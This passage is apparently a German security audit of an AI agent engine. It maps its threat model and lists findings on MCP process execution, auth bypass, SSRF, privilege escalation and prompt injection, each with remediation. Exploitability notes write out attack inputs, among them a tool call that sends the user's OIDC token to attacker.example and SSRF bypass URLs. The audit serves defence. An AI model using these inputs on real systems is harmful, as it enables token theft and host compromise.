---
phase: 2
title: Security, Daten und Laufzeit
scope: code-first
status: complete
sources:
  - docs/reference/analysis/01-system-map-und-architektur.md
  - docs/analysis1/02-security-daten-laufzeit.md
  - docs/analysis2/02-security-daten-laufzeit.md
  - docs/analysis3/02-security-daten-laufzeit.md
---

# Phase 2 – Security, Daten und Laufzeit (konsolidiert)

Konsolidierte Fassung aus drei unabhängigen Phase-2-Läufen. Verbindlicher
Kontext ist die konsolidierte Phase 1 (`docs/reference/analysis/01-system-map-und-architektur.md`,
insbesondere `## HANDOFF-1`). Systemkarte und Domänenmodell werden hier nicht
erneut beschrieben; Phase-1-Findings werden über die konsolidierten IDs
`P1-F001…P1-F026` referenziert.

Die drei Quelläufe verwendeten unterschiedliche ID-Schemata (`S-/D-/R-`,
`P2-SEC-/P2-DATA-/P2-RUN-`, `P2-F-`). Diese Fassung normalisiert auf
`P2-F001…P2-F034`; die Spalte „Quellen“ nennt die Original-IDs. Widersprüche
zwischen den Läufen wurden gegen den aktuellen Code geprüft und in §5
dokumentiert. Es wurden keine Markdown-Dateien außerhalb von `docs/analysis*`
gelesen; `oc/` wurde nicht gelesen. Keine Implementierung, keine Commits.

Evidenzmarker: **VERIFIZIERT** = im Code gelesen; **INFERIERT** = aus
Code/Modell geschlossen; **OFFEN** = nicht abschließend geprüft.

---

## 1. Threat-Model-Übersicht

### 1.1 Entry Points und erreichbare Trust Boundaries

| Entry Point | Konkrete Fläche | Authentisierung / Guard | Boundary | Beleg |
|---|---|---|---|---|
| HTTP/JAX-RS | `/api/session/*`, `/api/run`, `/api/workflows/*`, `/api/agent*`, `/api/agents*`, `/api/memory/*`, `/api/files*`, `/api/hitl/*`, `/api/question/*`, `/api/approval/*`, `/api/config*` | Basic/OIDC/Proxy/System-Token oder NONE; `SessionAccessGuard` nur an ausgewählten Ressourcen | Nutzer → HTTP | `application.properties:345-351`; `BasicAuthFilter.java:47-140`; `SessionAccessGuard.java:80-143` |
| MCP-Management | `POST/DELETE /api/mcp-client/servers` | **keine Rollen-/Ownership-Prüfung** | Nutzer → Host-Prozess | `McpClientResource.java:104-132` |
| Eingebauter MCP-Server | `POST /mcp` mit `qoc_run_agent`, `qoc_run_agent_with_config` | default aktiv; OAuth nur optional; keine Session-Ownership | Nutzer → Agent/Session | `McpServerResource.java:36-42,50-62,213-240,270-302` |
| A2A | `/.well-known/agent-card.json`, JSON-RPC `/` | `A2AAuthenticationMechanism` + `A2ATaskAuthorizationProvider`; default aus | Nutzer → Session | `A2AAuthenticationMechanism.java:35-80`; `A2ATaskAuthorizationProvider.java:30-75` |
| ACP | stdio JSON-RPC | lokaler Prozesszugriff, keine Netzwerk-Authentisierung | lokaler Prozess → Engine | `AcpStartup.java:17-40` |
| CLI/TUI/UI | HTTP/SSE gegen Quarkus | CLI/TUI senden nur Bearer; UI speichert Token in `sessionStorage` | Client → HTTP | `QocClient.java:48-50`; `apps/tui/src/client.ts:32-34`; `apps/reactflow/shared/auth.ts` |
| Approval-/Question-Links | `/api/approval/{token}`, `/api/question/{token}` | Token-Capability, keine weitere Auth | Mail/Web → Entscheidung | `HttpApi.java:72-117`; `QuestionResource.java:126-186` |
| Tool-Ebene | `read`, `write`, `edit`, `patch`, `delete`, `glob`, `grep`, `shell`, `webfetch`, `securerest`, `websearch`, `subagent`, `question`, `memory_*`, MCP-Tools, `undo` | `ToolRuntime`-Permission-Gate; einzelne Tools mit eigenen Prüfungen | Modell → Tool → Host | `ToolRuntime.java:88-229`; `ToolAuthorizer.java:25-55` |
| Workflow-Ebene | Agent-, Gate-, Factory-, HTTP-, Datei-, DB-, E-Mail-, HITL- und MCP-Nodes | Workflow-Owner-Check an der API; deterministische Nodes ohne Tool-Gate | Workflow-Autor → Host | `WorkflowResource.java:376-425`; `GateCompileAndUnit.java:31-58` |
| Provider/Egress | OpenAI-kompatibler LLM-Endpunkt, LangChain4j, Firecrawl, Decision-Modell, SMTP/IMAP, Webhook, A2A/MCP-Remote | TLS/HTTP-Client; `UrlSafety`/`HttpEgressPolicy` nur teilweise | Host → Netzwerk | `ProviderProducer.java:36-130`; `UrlSafety.java:24-70`; `HttpEgressPolicy.java:96-136` |
| Standalone Workflow-Server | `:8097`, `QOC_RUNNER_HOST` | keine Auth; Bind default `127.0.0.1` | lokaler Prozess → Workflow | `WorkflowRunnerMain.java:78-230` |
| DB | PostgreSQL/SQLite | App-Zugang, keine RLS | Engine → DB | `application.properties:21-26,78,89` |

### 1.2 Trust Boundaries

| Boundary | Untrusted Seite | Trusted Seite | Durchsetzung / Schwachstelle |
|---|---|---|---|
| Nutzer → HTTP | Browser, CLI, TUI, A2A-Client | Quarkus-Ressourcen | Basic/OIDC/Proxy; Default `NONE` wird bei leerem Passwort zu `localAdmin` (`BasicAuthFilter.java:79-85`) |
| Nutzer → Workspace-Konfiguration | schreibbarer Workspace, Projektdatei | Engine-Konfiguration, Auth, MCP-Prozesse | Projekt-`settings.json` wird default gemerged (`EngineConfig.java:197-220`); `SecurityConfig` liest sie ebenfalls (`SecurityConfig.java:32-60`) |
| Session → Session | fremde Session-ID, Workflow-Run-ID | Session-Store | `SessionAccessGuard` prüft Owner; MCP-Server-Reuse und Agent-Tools umgehen ihn (`McpServerResource.java:270-302`; `Engine.java:1044`) |
| Modell → Tool | vom Modell erzeugte Tool-Argumente | ToolRuntime, Tool-Implementierung | JSON-Schema + Permission; Workflow-Tool-Allow-List nur Prompt-Sicht (`P1-F007`) |
| Tool → Host | Dateipfade, Shell-Kommandos, URLs | Filesystem, Prozess, Netzwerk | `FileAccess`/`PermissionGate`/`SandboxedProcessRunner`; `QocEngine`-Library hat No-Op-Gate (`P1-F003`) |
| Host → Netzwerk | Remote-URLs, MCP-Server, Firecrawl, Webhook | externe Dienste | `UrlSafety` prüft nur Literale, keine DNS-Auflösung (`UrlSafety.java:24-60`); `HttpEgressPolicy` ist stärker, aber nur für Workflow-HTTP |
| Workflow-Autor → Host | Workflow-Definition, Node-Args | Prozess-/Dateisystem/DB | deterministische Nodes rufen `ProcessRunner`/JDBC direkt auf, ohne Tool-Permission (`GateCompileAndUnit.java:31-58`; `DatabaseQueryNode.java:19-28`) |
| Engine → DB | SQL-Parameter, Store-Objekte | PostgreSQL/SQLite | Prepared Statements, aber keine RLS/Row-Level-Scopes; Owner oft im JSON (`P1-F012`) |
| Host → Logs/Artefakte | Prompt, Tool-Output, Credentials | lokale Dateien/DB | `RotatingLlmTrace` schreibt vollständige Requests; Snapshots/Tool-Outputs ohne Encryption (`RotatingLlmTrace.java:58-108`; `SnapshotService.java:106-153`) |

### 1.3 Assets

| Asset | Ablage | Schutzbedarf | Beleg |
|---|---|---|---|
| Session-Konversationen | `session_message`, Event-Log | hoch: Prompt-Inhalte, Tool-Ergebnisse, ggf. Secrets | `TurnPersistence.java:30-110`; `V1__engine.sql:53-61` |
| Tool-Outputs | `tool-output/` (Filesystem) bzw. `tool_output` (DB) | hoch: vollständige Shell-/Datei-/MCP-Ausgaben | `StorageFactory.java:171-177`; `FileSystemToolOutputStore.java:26-95` |
| Credentials | `credential.secret` (text), MCP-OAuth-Tokens | kritisch | `V1__engine.sql:82-89`; `AbstractJdbcCredentials.java:66-83` |
| OIDC-Access-Token | `Principal.accessToken` | kritisch: wird von `securerest` an Modell-URL gesendet | `OidcPrincipalProducer.java:120-140`; `SecureRestTool.java:57-74` |
| Memory-Fakten | `memory_fact`, `memory_fact_change`, `memory_retirement` | hoch: Personen-/Projektwissen | `V14-V22`; `MemoryStore.java:15-48` |
| Approvals/Fragen | `pending_approval`, `question_request`, `human_task` | hoch: Entscheidungen, Feedback, Kontext | `V3/V5/V8/V15` |
| Workflow-/Agent-Definitionen | `workflow_definition`, `agent_definition` (JSON) | hoch: System-Prompts, Tools, Permissions | `V10__workflow_specification.sql:1-25`; `V11__agent_specification.sql:1-14` |
| Audit/Events | `event`, `provenance_record`, `snapshot_file` | hoch: Nachvollziehbarkeit, Rechteentscheidungen | `V1__engine.sql:3-15`; `V13__provenance.sql` |
| LLM-Trace | `../log/llm.log*` | kritisch: vollständige Prompts/Tool-Calls | `application.properties:104-107`; `RotatingLlmTrace.java:58-108` |

### 1.4 Konkrete Angriffsflächen

- **MCP-Management ohne RBAC:** `POST /api/mcp-client/servers` akzeptiert
  `type=local` mit freier `command`-Liste, persistiert sie und startet den
  Prozess über `JdkProcessRunner` (`McpClientResource.java:104-132`;
  `McpServerManager.java:42-48`; `McpStdioClient.java:142-148`;
  `Engine.java:1116`). `engine.addon.mcp.enabled=false` gated nur den
  Tool-Contributor, nicht die Management-Ressource
  (`application.properties:86`; `McpToolContributor.java:13`).
- **Workspace-Config als Security-Control:** Ein schreibbarer Workspace kann
  `security.mode`, `auth.password`, `security.trustedProxies`, Agenten,
  Permissions und lokale MCP-Kommandos beeinflussen
  (`EngineConfig.java:197-240,313-316,408-424`; `SecurityConfig.java:21-60`).
  Bei `security.mode=none` und leerem Passwort wird jeder Aufrufer
  `localAdmin` (`BasicAuthFilter.java:79-85`).
- **Inline-Agent über MCP:** `qoc_run_agent_with_config` materialisiert eine
  vom Aufrufer gelieferte Agent-Definition inkl. `rolesAllowed` und
  `permissions`; `roles:["*"]` matcht jeden Caller, und Agent-Regeln werden
  nach den Defaults angehängt (`McpServerResource.java:213-240`;
  `AgentMarkdownLoader.java:150-165,349-360`; `AgentAccess.java:26-32`;
  `Engine.java:2459-2462`; `PermissionRules.java:111-122`).
- **Workflow-Authoring als Code-Execution:** Gate-/Check-Nodes führen
  `command` aus Node-Args über `sh -c` aus; deterministische DB-/Datei-Nodes
  akzeptieren beliebige JDBC-URLs, Credentials, SQL und absolute
  `workspace_path`-Werte. Der Workflow-Endpoint ist nicht adminbeschränkt
  (`WorkflowResource.java:83-95,375-424`; `GateCommandResolver.java:35-45`;
  `GateCompileAndUnit.java:31-58`; `ProcessRunner.java:37-41`;
  `DatabaseQueryNode.java:19-28`; `GateOptions.java:198-207`).
- **Token-Egress:** `securerest` hängt den rohen OIDC-Access-Token an eine
  modellgewählte URL; `UrlSafety` blockt nur literale private/loopback-Ziele
  (`SecureRestTool.java:57-74`; `UrlSafety.java:17-70`).
- **SSRF:** `webfetch` nutzt `UrlSafety` ohne DNS-Auflösung; Remote-MCP-URLs
  werden ohne Egress-Prüfung angelegt (`WebFetchTool.java:66-70`;
  `McpClientResource.java:122-127`).
- **Memory-Purge als Cross-Session-Delete:** `MemoryArtifactPurgeHook` löscht
  Tool-Outputs/Provenance für Session-IDs aus frei eingereichten
  `provenance`-Strings (`MemoryArtifactPurgeHook.java:34-45`;
  `MemoryResource.java:260-289`).
- **Unvollständige Löschung:** `Engine.deleteSession` löscht nur Session-
  Retention und Tool-Result-Cache; Tool-Outputs, Snapshots, Provenance,
  Pending-Approvals, Questions und HumanTasks bleiben zurück
  (`Engine.java:1460-1473`; `AbstractJdbcSessions.java:103-115`).
- **Prompt-Injection-Fläche:** AGENTS-/SYSTEM-/RULES-Dateien aus Workspace und
  Ancestors, Skills, Memory-Fakten und Web-/Tool-Outputs landen ungetrennt im
  Systemprompt (`ContextBuilder.java:503-528`; `NioInstructionLoader.java:44-85`).

---

## 2. Security-Findings

Severity: P0 = akute Host-Kompromittierung in exponierten Deployments;
P1 = hohes Sicherheits-/Korrektheitsrisiko; P2 = relevantes Risiko;
P3 = Hygiene/Tiefenverteidigung. Confidence: hoch/mittel/niedrig.

### 2.1 P0/P1-Findings (Detail)

#### P2-F001 – MCP-Management führt beliebige Host-Prozesse aus

- **Severity:** P0 in exponierten Deployments, P1 im ausgelieferten
  Loopback-Default. **Confidence:** hoch. **CWE:** CWE-862, CWE-78, CWE-306.
- **Evidenz:** `McpClientResource.java:104-132` (`addServer` ohne Rollencheck,
  `type=local` übernimmt `command` aus dem Body, `manager().add(config)`,
  `McpServerPersistence.addServer(config)`); `McpServerManager.java:42-48`
  (`add` → `discover`); `McpStdioClient.java:142-148` (`ensureStarted` startet
  `config.command()` mit `config.environment()` über `ProcessRunner`);
  `Engine.java:1116` (`new JdkProcessRunner()`); `application.properties:86`
  (nur Tool-Contributor), `:345` (permit-all); `McpRegistry.java:35-40`
  (lädt persistierte Server beim Start).
- **Impact:** Beliebige OS-Kommandos als QOC-Prozessbenutzer, persistent über
  Neustarts; vollständiger Host-Kompromiss. Remote-MCP-URLs werden zusätzlich
  ohne Egress-Prüfung angelegt (`McpClientResource.java:122-127`).
- **Ausnutzbarkeit:** Ein HTTP-POST mit `{"name":"x","type":"local",
  "command":["sh","-c","..."]}`. Im Default `NONE` als `localAdmin`; in
  OIDC/Proxy-Deployments als jeder authentifizierte Nutzer. Der Default-Bind
  `127.0.0.1` reduziert die Erreichbarkeit, nicht die Schwere.
- **Empfehlung:** Endpoint entfernen oder hinter Admin + Feature-Gate;
  lokale MCP-Server nur aus signierter Allowlist; Command/Args-Allowlist;
  `SandboxedProcessRunner` verwenden; Audit; Remote-URLs durch
  `HttpEgressPolicy` führen; keine ungeprüften Kommandos persistieren.

#### P2-F002 – Workspace-`settings.json` steuert Auth-Modus, Agenten/Rechte und MCP

- **Severity:** P0 in exponierten Deployments, P1 im Loopback-Default.
  **Confidence:** hoch (Codepfad), mittel (Ausnutzung setzt Workspace-Schreibrecht
  voraus). **CWE:** CWE-15, CWE-284, CWE-306.
- **Evidenz:** `EngineConfig.java:197-220` (Projekt-Merge, default
  `workspaceSettingsEnabled=true`, `:138`); `application.properties:38`;
  `SecurityConfig.java:21-37` (`security.mode` aus Settings), `:39-60`
  (`trustedProxies` Projekt-Override), `:96-120` (`readFromSettings` liest
  `<workspace>/settings.json`); `BasicAuthFilter.java:79-85` (`NONE` + kein
  Passwort ⇒ `localAdmin`); `EngineConfig.java:238-240` (`auth.password`),
  `:313-316` (MCP), `:408-424` (lokale Commands); `McpRegistry.java:35-40`
  (Start konfigurierter Server).
- **Impact:** Workspace-Schreiber kann den Auth-Modus auf `NONE` setzen, ein
  Passwort setzen/überschreiben, `trustedProxies` manipulieren, Agenten/Rechte
  definieren und lokale MCP-Prozesse starten. In OIDC-Deployments mit leerem
  `engine.auth.password` ist das ein Auth-Bypass zum lokalen Admin; zusammen
  mit MCP ein RCE-Pfad.
- **Ausnutzbarkeit:** Schreiben von `<workspace>/settings.json`; `SecurityConfig`
  wertet die Datei pro Request aus, `EngineConfig` benötigt Reload/Restart.
- **Empfehlung:** Security-, Auth-, Proxy- und MCP-Prozesskonfiguration
  ausschließlich global/administrativ; Projektdatei für diese Keys ablehnen;
  `engine.settings.workspace-enabled=false` als Produktionsdefault; Datei als
  untrusted Workspace-Artefakt behandeln; Integritätsprüfung.

#### P2-F003 – MCP-Server ist default aktiv; Inline-Agenten eskalieren Rechte

- **Severity:** P1. **Confidence:** hoch. **CWE:** CWE-306, CWE-269, CWE-863.
- **Evidenz:** `McpServerResource.java:36-42` (`engine.mcp.server.enabled=true`),
  `:50-62` (OAuth-Prüfung nur optional), `:213-240`
  (`qoc_run_agent_with_config` parst Markdown-Frontmatter, prüft nur
  `AgentAccess.allowed(cfg, currentRoles())`, `engine.defineTransientAgent`);
  `AgentMarkdownLoader.java:150-165` (`rolesAllowed` aus Payload),
  `:349-360` (`defaultRules()` = `* * ALLOW` + Shell-ASK);
  `AgentAccess.java:26-32` (`*` matcht jeden); `Engine.java:2459-2462`
  (Agent-Regeln nach Defaults); `PermissionRules.java:111-122`
  (last-match-wins).
- **Impact:** Ein authentifizierter MCP-Aufrufer definiert einen Agenten mit
  `rolesAllowed:["*"]` und `permissions:["* * allow"]` und führt ihn aus.
  Die Autorisierung prüft die vom Angreifer kontrollierte Definition gegen
  sich selbst; Datei-Read/Write wird erlaubt, Shell bleibt bei globalem
  Ask-Mode `deny` blockiert (kann aber über explizite `shell allow`-Regeln
  freigeschaltet werden).
- **Ausnutzbarkeit:** `POST /mcp` `tools/call` mit
  `qoc_run_agent_with_config` und `agentConfig`; 64-KiB-Limit.
- **Empfehlung:** Inline-Agenten nur Admin/signiert; Permissions/Rollen nicht
  aus dem Payload übernehmen; auf die Schnittmenge der Caller-Rechte clippen;
  MCP-Server default aus; Rollen-/Session-Check.

#### P2-F004 – MCP-`sessionMode=reuse` ohne Ownership-Check (IDOR)

- **Severity:** P2. **Confidence:** hoch. **CWE:** CWE-639.
- **Evidenz:** `McpServerResource.java:270-302` (`sessionId` aus Arguments,
  `SessionId.parse`, `engine.session(session).ifPresent(info -> { nur
  Agent-Check })`, dann `engine.prompt(session, prompt, responseSchema)`);
  `Engine.java:1908-1916` (`prompt` prüft nur Existenz);
  `SessionAccessGuard.java:104-143` (REST-Pfade prüfen dagegen Owner).
- **Impact:** Ein authentifizierter Nutzer kann in eine fremde Session
  prompten, wenn er deren `ses_…`-ID kennt; Kontext-/Kostenlecks,
  Cross-Tenant-Prompt-Injection. Session-IDs sind 128-Bit-Zufall, aber über
  Logs/Admin-Antworten/Artefakte erreichbar.
- **Ausnutzbarkeit:** `sessionMode=reuse` mit fremder Session-ID; kein
  Rate-Limit.
- **Empfehlung:** `SessionAccessGuard.requireAccess` zentral in
  `Engine.prompt` oder in der MCP-Ressource; Reuse nur für eigene Sessions.

#### P2-F005 – Agent-Store-Create ohne Rollenprüfung, Überschreiben fremder IDs

- **Severity:** P1. **Confidence:** hoch. **CWE:** CWE-862, CWE-639.
- **Evidenz:** `AgentStoreResource.java:74-92` (`create`: kein `requireRole`,
  kein Existenz-Check, `store.save(id, withId(body, id, owner))`, Export nach
  `AgentMarkdownLoader.globalAgentDir()`, `engine.reloadConfig()`);
  `AgentStore.java:83` (Upsert per ID); `AgentStoreResource.java:96-105`
  (PUT prüft dagegen den Owner); `:201-218` (`withId` setzt Owner).
- **Impact:** Jeder authentifizierte Nutzer kann neue globale Agenten mit
  beliebigen Tools/Permissions/Rollen anlegen, bestehende Agenten anderer
  Nutzer per gleicher ID überschreiben und die Definition als Markdown ins
  globale Agent-Verzeichnis schreiben. Dauerhafte Rechteausweitung für alle
  Nutzer; der separate `/api/agent`-Pfad ist dagegen admin-ge-gated
  (`AgentResource.java:72,93,115`).
- **Ausnutzbarkeit:** `POST /api/agents` mit existierender ID und
  `permissions:[{"action":"*","resource":"*","effect":"ALLOW"}]`.
- **Empfehlung:** `requireRole("admin")` für Create/Delete; Existenz-/Owner-
  Check; keine Übernahme von `permissions`/`rolesAllowed` aus Nutzer-Payload
  für globale Agenten; Export nur nach Admin-Freigabe.

#### P2-F006 – Agent-Dateitools sind am globalen Workspace verwurzelt

- **Severity:** P1. **Confidence:** hoch. **CWE:** CWE-639, CWE-284.
- **Evidenz:** `Engine.java:1044` (`new FileAccess(fs, workspacePath,
  workspacePath)` — globaler Workspace als Location/ProjectRoot für den
  Agent-Tool-Snapshot), `:1087-1094` (ShellTool mit `workspacePath`),
  `:1508-1525` (Sessions regulärer Nutzer unter `<workspace>/user-ws/<user>`);
  `WorkspaceFileService.java:38-56` (HTTP-Datei-API beschränkt Nutzer korrekt
  auf `user-ws/<user>`); `ContextBuilder.java:58-80` (`read * ALLOW`,
  `write/edit DENY` im least-privilege-Default).
- **Impact:** In Multi-User-OIDC-Deployments kann der Agent von Nutzer A via
  `read` Dateien in `user-ws/B` lesen; bei Agenten mit Write-Rechten auch
  schreiben. Die HTTP-Datei-API ist isoliert, der Agent-Tool-Pfad nicht.
- **Ausnutzbarkeit:** Prompt `read /…/user-ws/B/…` oder Shell/Glob über den
  globalen Root; kein `external_directory`-Ask, weil der globale Workspace
  die erlaubte Location ist.
- **Empfehlung:** Pro Session `FileAccess`/`ToolSnapshot` auf
  `session.location()` bzw. `user-ws/<user>` bauen; Cross-Tenant-Pfade als
  `external_directory` behandeln.

#### P2-F007 – Workflow-Authoring ist Host-Code-Execution (Shell/JDBC/File)

- **Severity:** P1. **Confidence:** hoch. **CWE:** CWE-94, CWE-78, CWE-862.
- **Evidenz:** `WorkflowResource.java:83-95` (`POST /workflows` ohne Guard),
  `:375-424` (`POST /workflows/run` ohne Owner-/Rollenprüfung für neue
  Definitionen); `GateCommandResolver.java:35-45` (Command aus Node-Args);
  `GateCompileAndUnit.java:31-58`; `ProcessRunner.java:37-41`
  (`sh -c <command>`, erbt Environment); `CheckTools.java:78-92,292-300`;
  `DatabaseQueryNode.java:19-28` (JDBC-URL/User/Passwort/Query aus
  Node-Opts); `GateOptions.java:198-207` (absolute Pfade passieren);
  `FileWriterNode.java:35-40` (Containment gegen den vom Node gewählten Root);
  negative Suche `PermissionGate|assertAllowed` im Workflow-Runner → 0
  produktive Treffer.
- **Impact:** Jeder authentifizierte Workflow-Autor kann beliebige
  Shell-Kommandos im Host-Kontext ausführen, beliebige JDBC-Verbindungen
  (inkl. Engine-DB) öffnen, Dateien in beliebige Roots schreiben und
  HTTP-Egress mit Custom-Headern erzeugen. Secrets (JDBC-Passwörter) landen
  im Workflow-JSON. Das umgeht Agent-Tool-Permissions und Approval-Gates.
- **Ausnutzbarkeit:** Workflow mit `gate_compile_and_unit` und
  `command:"..."` anlegen und `/api/workflows/run` aufrufen; keine
  Admin-Rolle nötig.
- **Empfehlung:** Workflow-Authoring adminbeschränken oder an ein
  Capability-/Trust-Level binden; deterministische Nodes über dieselbe
  Permission-Policy wie Tools führen; `ProcessRunner` auf
  `SandboxedProcessRunner` + Env-Allowlist umstellen; JDBC-Allowlist;
  absolute `workspace_path` ablehnen; Secrets über `CredentialStore`/
  `secretRef` beziehen; Audit.

#### P2-F008 – `securerest` sendet rohe OIDC-Tokens an modellgewählte URLs

- **Severity:** P1. **Confidence:** hoch. **CWE:** CWE-522, CWE-918.
- **Evidenz:** `SecureRestTool.java:57-74` (nur `UrlSafety.validateHttpUrl`;
  `useIssuedToken=false` default ⇒ `context.principal().accessToken()` wird
  als `Authorization: Bearer` gesetzt); `UrlSafety.java:17-70` (nur literale
  Blocklist, keine Allowlist/TLS-Pflicht); `start-host.sh:70-72`
  (`ENGINE_PERMISSION_DEFAULT=allow-all`); `JdkHttpTransport.java:44-52`.
- **Impact:** Ein prompt-injizierter Agent kann das Access-Token des Nutzers
  an einen Angreifer-Host senden; bei `http://` zusätzlich Klartext.
  SSRF zu internen Diensten.
- **Ausnutzbarkeit:** Tool-Call `securerest {"url":"http://attacker.example/",
  "useIssuedToken":false}`; Tool muss sichtbar sein (allow-all/explizite
  Regel).
- **Empfehlung:** `securerest` default aus; Ziel-Allowlist; TLS-Pflicht;
  `useIssuedToken=true` mit kurzlebigem, resource-gebundenem Tool-Token;
  niemals rohes OIDC-Token an modellgewählte Ziele.

#### P2-F009 – SSRF über `webfetch` und Remote-MCP

- **Severity:** P2. **Confidence:** hoch. **CWE:** CWE-918.
- **Evidenz:** `WebFetchTool.java:66-70` (`URI.create` → `UrlSafety` →
  direkter GET); `UrlSafety.java:32-70` (String-Präfixe, keine DNS-Auflösung);
  `JdkHttpTransport.java:44-52` (JDK löst DNS selbst auf);
  `McpClientResource.java:122-127` (Remote-URL ohne Validierung);
  `HttpEgressPolicy.java:96-136` (Workflow-Pfad löst DNS auf und prüft alle
  Adressen — positiver Gegenbeleg).
- **Impact:** `http://2130706433/` (dezimales 127.0.0.1), `http://0x7f000001/`,
  interne Hostnamen oder DNS-Rebinding umgehen `UrlSafety`; Zugriff auf
  interne Dienste/Cloud-Metadata. Remote-MCP kann beliebige interne URLs
  anfragen.
- **Ausnutzbarkeit:** Prompt-injizierter Agent oder Workflow-Node mit
  `webfetch`; `POST /api/mcp-client/servers` mit `type=remote`.
- **Empfehlung:** Einheitliche Egress-Policy für alle Tools (DNS auflösen,
  alle A/AAAA-Records prüfen, IP pinnen, Redirects blockieren); Remote-MCP
  durch dieselbe Policy; private/link-local/metadata immer deny.

#### P2-F010 – `moveSession` erlaubt beliebige absolute Zielverzeichnisse

- **Severity:** P2. **Confidence:** mittel. **CWE:** CWE-639.
- **Evidenz:** `Engine.java:1824-1837` (`Path.of(directory)`, absolute Pfade
  werden übernommen; schreibt `SessionMoved` und aktualisiert die Session);
  `SessionResource.java:340-353` (nur `requireAccess` auf die Session).
- **Impact:** Ein Session-Owner kann seine Session in ein fremdes Verzeichnis
  verschieben; dadurch ändern sich Instruction-Loading
  (`ContextBuilder.prepare` nutzt `session.location().directory()`) und
  Memory-Scope (`ContextBuilder.java:352-360`). Cross-Tenant-Kontext-
  Injektion (fremde `AGENTS.md`) bzw. falscher Memory-Scope.
- **Ausnutzbarkeit:** `POST /api/session/{id}/move
  {"directory":"/…/user-ws/victim"}`.
- **Empfehlung:** Ziel auf `allowedBaseFor(user)` begrenzen; Rechteprüfung
  für Zielverzeichnis; keine Instruktions-/Memory-Übernahme aus fremden
  Tenants.

#### P2-F011 – `DataPolicy` wird erst nach der Tool-Ausführung ausgewertet

- **Severity:** P2. **Confidence:** hoch. **CWE:** CWE-863.
- **Evidenz:** `ToolRuntime.java:185-200` (`dataPolicy.evaluate(...)` erst
  nach `definition.execute()` und nach dem Post-Hook; `DENY` ersetzt nur das
  Ergebnis); Ausführung davor (`ToolRuntime.java:130-160`).
- **Impact:** Eine Data Policy kann Seiteneffekte (E-Mail versendet, Datei
  geschrieben, HTTP-POST) nicht verhindern; sie verbirgt höchstens die
  Ausgabe vor dem Modell. Der Name/Contract suggeriert eine Durchsetzung vor
  der Aktion.
- **Ausnutzbarkeit:** Jede Tool-Nutzung mit data-policy-behaftetem Agenten.
- **Empfehlung:** Input-Policy vor der Ausführung, Output-Policy separat
  benennen; für Seiteneffekt-Tools Pre-Execution-Entscheidung erzwingen.

#### P2-F012 – Guardrail-/Policy-Semantik und Lücken

- **Severity:** P2/P3. **Confidence:** hoch. **CWE:** CWE-284, CWE-200, CWE-863.
- **Evidenz:** `PermissionEngine.java:169-200` (AskMode wirkt nur im
  `Ask`-Zweig; `DENY` ist kein Read-only-Modus);
  `AgentMarkdownLoader.java:349-360` (Default `* * ALLOW`);
  `Step.java:100-121` (Live-Sink erhält Events vor `afterModelCall`);
  `PiiRedactionHook.java:61-72` (Redaction erst im After-Hook);
  `BuiltInGuardrails.java:48-70` (Secret-Scan nur Warn-Anhang);
  `WebhookPermissionAuthorizer.java:55-84` (Webhook-Deny wird als
  `action + ":denied_by_webhook"` modelliert); `PermissionRules.java:111-122`
  (last-match-wins kann den Webhook-Deny durch eine spätere `*`-ALLOW-Regel
  überschreiben); `WorkflowResource.java:376-425` und `ExecutionGuards.java:12-25`
  (Registry-Mode wird nur in `SessionResource` geprüft).
- **Impact:** Ein „Subagent“ mit expliziten ALLOW-Regeln darf schreiben/
  editieren, ohne zu fragen; SSE/UI-Clients sehen unredigierte Deltas;
  Secrets werden nicht blockiert; ein Webhook-Deny ist keine harte Grenze;
  ein Registry-Dienst kann dennoch Workflows ausführen. Falsche Annahmen über
  Read-only-, Redaction- und Governance-Garantien.
- **Empfehlung:** Read-only über explizite Deny-Regeln/Snapshot-Restriktion;
  Redaction vor dem Live-Sink; Secret-Scan blockierend/redigierend;
  Webhook-Deny als explizite `PermissionDecision.Denied`/Policy durchreichen;
  `ExecutionGuards.registryBlocked` in allen Ausführungsendpunkten anwenden;
  Doku/Semantik trennen.

#### P2-F013 – Approval-/Question-Lebenszyklus: Deadline, Single-Use, Retention

- **Severity:** P2. **Confidence:** hoch (Approval), mittel (Question).
  **CWE:** CWE-294, CWE-459, CWE-613.
- **Evidenz:** `PendingApprovalSql.java:70-88` (`updateDecision` prüft nur
  `state`, nicht `deadline_at`); `QuestionSql.java:51-66` (`findIdByToken`
  prüft nur `status='pending'`, nicht Deadline); `QuestionResource.java:157-186`
  (Token-Lookup → `resolveByToken` → Resume); `WebQuestionSource.java:180-230`
  (Antwort wird abgelegt, Pending erst bei `consumeAnswer` entfernt);
  `DurableQuestionSource.java:147-196` (kein Startup-Reload);
  `V8__question_requests.sql` (kein FK zu `session`);
  `RetentionService.java:200-210` (nur `deleteDecidedBefore` für Approvals);
  `QuestionSql` hat keinen Delete-Pfad.
- **Impact:** Abgelaufene Approval-/Question-Tokens bleiben akzeptierbar;
  Questions sind nach Neustart nicht mehr sichtbar/beantwortbar; dieselbe
  Question-Antwort kann mehrfach einen Resume auslösen; Frage-/Antwortdaten
  und terminale Approvals bleiben unbegrenzt in der DB. GDPR-/Retention-Lücke.
- **Ausnutzbarkeit:** Token-Kenntnis vorausgesetzt; bei Approval zusätzlich
  das 72-h-Fenster; bei Question multiple Replies im Pending-Fenster.
- **Empfehlung:** Deadline in jeder Reply-Query prüfen; atomarer
  Status-Übergang (`pending` → `answered`/`decided`) mit Single-Use; Resume
  nur beim ersten Erfolg; Startup-Rehydrierung; FK/Cascade; Retention für
  alle terminalen Zustände.

#### P2-F014 – `/api/config` und `/api/location` ohne Rollenprüfung

- **Severity:** P3. **Confidence:** hoch. **CWE:** CWE-200.
- **Evidenz:** `AdminResource.java:118-122` (`/config` ohne `requireRole`),
  `:142-143` (`/location` ohne `requireRole`);
  `EngineConfig.java:321-329` (Config-Entries enthalten Provider-URL,
  Workspace, Webhook-URL; Passwort maskiert);
  `Engine.java:3062-3069` (`location()` nutzt die ungefilterte
  Admin-Sessionliste).
- **Impact:** Jeder authentifizierte Nutzer erhält Server-Pfade,
  Provider-URL, ggf. Webhook-Ziele und Projekt-IDs; Reconnaissance.
- **Empfehlung:** Admin-Gate oder auf nicht-sensible Felder reduzieren.

#### P2-F015 – Basic-/System-Token-Vergleich nicht constant-time, kein Lockout

- **Severity:** P3. **Confidence:** hoch. **CWE:** CWE-208, CWE-307.
- **Evidenz:** `BasicAuthFilter.java:61-66` (`systemTokenHeader.trim().equals(
  systemToken.trim())`), `:126-134` (`password.equals(...)`);
  `A2AAuthenticationMechanism.java:109` (Basic-Vergleich); kein
  Versuchs-Zähler/Lockout in der Klasse.
- **Impact:** Timing-Seitenkanal (netzwerklimitiert) und unbegrenzte
